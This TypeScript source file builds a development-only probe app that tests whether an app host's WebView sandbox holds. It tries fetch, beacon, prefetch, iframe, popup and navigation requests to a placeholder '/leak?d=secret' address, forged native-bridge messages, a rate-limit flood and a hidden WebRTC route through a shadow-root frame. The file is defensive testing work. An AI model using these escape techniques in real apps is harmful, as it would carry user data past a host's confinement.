/**
 * An app that tries to leave, for the dev-only page `/apps-host-probe` (../../screens/apps-host-probe.tsx): it runs the host's escape attempts on a real device and
 * tells the host what happened through the bridge (`ui.toast("key=value")`), so a rig reads the verdicts from the screen (a uiautomator dump on Android).
 * Every attempt that should be refused reports `refused`; the screen's own lines (`heartbeat`, `blocked`, `direct`) say what the host saw.
 */

import { mintDevBundle, type VerifiedBundle } from "./bundle";

export type ProbePhase = "escape" | "navigate";

const BODY = String.raw`<!doctype html><body style="font:16px sans-serif;margin:0">
<p><a id="link" href="TARGET/leak?d=secret" style="display:block;padding:24px;background:#cde">Tap this link</a></p>
<form id="form" action="TARGET/form"><button id="send" style="display:block;width:100%;padding:24px">Send this form</button></form>
<script>
var ONLY = "ONLYSTEP";
function say(k, v) { sylo.ui.toast(k + "=" + v); }
async function call(m, a) { try { return "ok:" + (await sylo.call(m, a)); } catch (e) { return "refused:" + e.code; } }
function image(src) { return new Promise(function (ok) { var i = new Image(); i.onload = function () { ok("loaded"); }; i.onerror = function () { ok("refused"); }; i.src = src; }); }
function insert(tag, props) { var e = document.createElement(tag); Object.assign(e, props); (tag === "link" ? document.head : document.body).appendChild(e); return "inserted"; }
var taps = 0;
document.addEventListener("click", function () { say("taps", ++taps); });
var beats = 0;
var beat = setInterval(function () { say("heartbeat", ++beats); }, 1000);
var steps = {
  fetch: async function () { try { await fetch("TARGET/leak?d=secret"); return "allowed"; } catch (e) { return "refused"; } },
  xhr: async function () { try { await new Promise(function (ok, no) { var x = new XMLHttpRequest(); x.open("GET", "TARGET/"); x.onload = ok; x.onerror = no; x.send(); }); return "allowed"; } catch (e) { return "refused"; } },
  websocket: function () { new WebSocket("TARGETWS/"); return "constructed"; },
  eventSource: function () { new EventSource("TARGET/sse"); return "constructed"; },
  beacon: function () { return navigator.sendBeacon("TARGET/b", "d") ? "queued" : "refused"; },
  networkImage: function () { return image("TARGET/p.png"); },
  prefetchLink: function () { return insert("link", { rel: "prefetch", href: "TARGET/prefetch" }); },
  preconnectLink: function () { return insert("link", { rel: "preconnect", href: "TARGET" }); },
  dnsPrefetchLink: function () { return insert("link", { rel: "dns-prefetch", href: "TARGET" }); },
  prerenderLink: function () { return insert("link", { rel: "prerender", href: "TARGET/prerender" }); },
  frameSrc: function () { return insert("iframe", { src: "TARGET/frame" }); },
  formSubmit: function () { document.getElementById("form").submit(); return "submitted"; },
  anchorClick: function () { var a = document.createElement("a"); a.href = "TARGET/anchor"; a.ping = "TARGET/ping"; document.body.appendChild(a); a.click(); return "clicked"; },
  popup: function () { var w = window["op" + "en"]("TARGET/leak"); return w ? "opened" : "refused"; },
  topNav: function () { window.top.location = "TARGET/top"; return "assigned"; },
  parentNav: function () { window.parent.location = "TARGET/parent"; return "assigned"; },
  top: function () { return window.top.location.href; },
  parentDocument: function () { return window.parent.document.title; },
  storage: function () { return window.localStorage.length; },
  cookie: function () { return document.cookie; },
  alert: function () { alert("x"); return "returned"; },
  rtc: function () { return typeof RTCPeerConnection + "," + typeof webkitRTCPeerConnection; },
  // WebRTC by the route no script in this window can close: a declarative shadow tree holding a frame, made by the parser, whose window is new. It asks a STUN server and a TURN server named
  // TARGET's host and port (a listener's: UDP for the STUN binding, a TCP connection for the TURN allocation): a hit there is the lookup and the packet or the connection leaving. The frame says what its window holds (rtc: and the type).
  shadowRtc: function () {
    return new Promise(function (ok) {
      addEventListener("message", function (e) { if (typeof e.data === "string" && e.data.indexOf("rtc:") === 0) { ok(e.data); } });
      var host = "TARGET".replace(/^https?:\/\//, "");
      var inner = "<script>try{var p=new RTCPeerConnection({iceServers:[{urls:'stun:" + host + "'},{urls:'turn:" + host + "?transport=tcp',username:'u',credential:'c'}]});p.createDataChannel('x');p.createOffer().then(function(o){return p.setLocalDescription(o)});parent.postMessage('rtc:'+typeof RTCPeerConnection,'*')}catch(e){parent.postMessage('rtc:'+e.name,'*')}<\/script>";
      try { document.body.setHTMLUnsafe('<div><template shadowrootmode="open"><iframe srcdoc="' + inner.replace(/"/g, "&quot;") + '"></iframe></template></div>'); } catch (e) { ok("rtc:no-setHTMLUnsafe"); }
      setTimeout(function () { ok("rtc:silent"); }, 2500);
    });
  },
  nativeObject: function () { return typeof window.ReactNativeWebView + "," + typeof (window.webkit && window.webkit.messageHandlers); },
  getUserMedia: function () { return navigator.mediaDevices ? navigator.mediaDevices.getUserMedia({ audio: true }).then(function () { return "granted"; }, function (e) { return "refused:" + e.name; }) : "none"; },
  geolocation: function () { return new Promise(function (ok) { navigator.geolocation.getCurrentPosition(function () { ok("granted"); }, function (e) { ok("refused:" + e.code); }); }); },
  dataImage: function () { return image("data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw=="); },
  ownRow: function () { return call("kv.get", { key: "k" }); },
  otherTable: function () { return call("db.list", { table: "accounts" }); },
  ungranted: function () { return call("ai.ask", { prompt: "x" }); },
  network: function () { return call("net.fetch", { url: "TARGET" }); },
  oversize: function () { return call("kv.set", { value: "x".repeat(300000) }); },
  // the native channel, written by hand from the app's own frame: where the platform puts it there, a call made this way is checked the same
  directCall: function () { window.ReactNativeWebView.postMessage('c{"id":"direct-1","method":"kv.set","args":{"key":"direct-call"}}'); return "sent"; },
  directNotice: function () { window.ReactNativeWebView.postMessage("nforged"); return "sent"; },
  directUnwrapped: function () { window.ReactNativeWebView.postMessage('{"id":"direct-2","method":"kv.set","args":{"key":"direct-unwrapped"}}'); return "sent"; },
  nestedFrame: function () { document.body.appendChild(document.createElement("iframe")).srcdoc = "<script>top.postMessage('x','*');parent.postMessage('x','*')<\/script>"; return "inserted"; },
  flood: async function () {
    var out = await Promise.all(Array.from({ length: 120 }, function () { return call("kv.get", { key: "k" }); }));
    // after the flood's second is over, so what follows is not itself refused
    await new Promise(function (ok) { setTimeout(ok, 1200); });
    return out.filter(function (r) { return r === "ok:v"; }).length + " ok, " + out.filter(function (r) { return r === "refused:rate_limited"; }).length + " limited";
  },
  frames: function () { return document.querySelectorAll("iframe").length + "," + window.length; }
};
(async function () {
  for (var k in steps) {
    if (ONLY && ONLY !== k) { continue; }
    var t0 = Date.now();
    var verdict;
    try { verdict = await steps[k](); } catch (e) { verdict = "refused:" + e.name; }
    // when it ran, by the page's clock, so a listener's log can be laid against it; a pause after it, so one step's late arrivals are not taken for the next's
    say(k, verdict + " @" + t0 + "-" + Date.now());
    await new Promise(function (ok) { setTimeout(ok, 1500); });
  }
  say("done", "1");
  PHASE_STEP
})();
</script>`;

const TARGET = /^https?:\/\/[\w.:-]+$/u;
const ONLY = /^\w+$/u;

/** `value` when it can be the address the probe's attempts reach for (an http or https origin, no path, query or quote), else `undefined`. */
export function probeTarget(value: unknown): string | undefined {
  return typeof value === "string" && TARGET.test(value) ? value : undefined;
}

/** `value` when it can name one attempt (word characters only), else `undefined`. */
export function probeOnly(value: unknown): string | undefined {
  return typeof value === "string" && ONLY.test(value) ? value : undefined;
}

/**
 * The probe's HTML for a phase. `only` runs one attempt by name (to tell which of them reached a listener); `target` is where every attempt reaches for (a rig points it at a
 * listener it runs and expects nothing to arrive). The `navigate` phase ends by sending the frame there, which the host's policy must refuse. Both strings go into the page's
 * markup and script, so they are checked here, by whoever calls: a `target` that is not an origin or an `only` that is not one word throws a `RangeError` and makes no page.
 */
export function probeApp(phase: ProbePhase, target = "https://example.com", only = ""): string {
  if (phase !== "escape" && phase !== "navigate") throw new RangeError("the probe has an escape phase and a navigate phase");
  if (probeTarget(target) === undefined) throw new RangeError("the probe's target is an http or https origin");
  if (only !== "" && probeOnly(only) === undefined) throw new RangeError("the probe's `only` is the name of one attempt");
  // the escape phase stops its heartbeat when it is done (a screen that changes every second is never still for a rig's dump); the navigate phase keeps it, to show the frame blank after
  const step = phase === "navigate" ? 'setTimeout(function () { location.href = "TARGET/leak?d=secret"; }, 2500);' : "clearInterval(beat);";
  return BODY.replace("PHASE_STEP", step)
    .replace("ONLYSTEP", () => only)
    .replaceAll("TARGETWS", () => target.replace(/^http/u, "ws"))
    .replaceAll("TARGET", () => target);
}

const PROBE_REVIEWED_DAY = "2026-11-05";
const PROBE_MANIFEST = { name: "Probe", tables: { items: {} }, capabilities: [] } as const;

/**
 * The probe as a bundle AppHost runs, with the review of an app that is code of this repo (read in review with the host it tests) or, with `reviewed: false`, none, to show
 * the host's refusal; its manifest is sealed in. The one caller of `mintDevBundle` (./bundle.ts), which throws outside a development build, so there is no reviewed probe, as a
 * value or as a function, in a store or production build. Each call is a new bundle; the probe's screen makes one for each run. `probeApp` checks `target` and `only`.
 */
export function probeBundle(
  phase: ProbePhase,
  options: { readonly target?: string; readonly only?: string; readonly run: number; readonly reviewed: boolean },
): VerifiedBundle {
  if (!Number.isSafeInteger(options.run)) throw new RangeError("the probe's run is a whole number");
  return mintDevBundle(
    "probe",
    PROBE_MANIFEST,
    `${probeApp(phase, options.target, options.only)}<!-- run ${options.run} -->`,
    options.reviewed ? PROBE_REVIEWED_DAY : undefined,
  );
}
